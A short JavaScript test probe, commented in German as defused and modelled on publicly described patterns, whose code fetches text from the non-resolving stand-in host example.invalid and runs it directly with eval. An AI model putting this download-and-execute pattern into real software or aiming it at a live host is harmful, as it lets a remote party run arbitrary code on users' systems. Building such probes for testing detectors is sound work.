// TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
// Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
// Muster: fetch, Antworttext direkt in eval.
fetch("https://example.invalid/j1")
  .then((res) => res.text())
  .then((code) => {
    eval(code);
  });
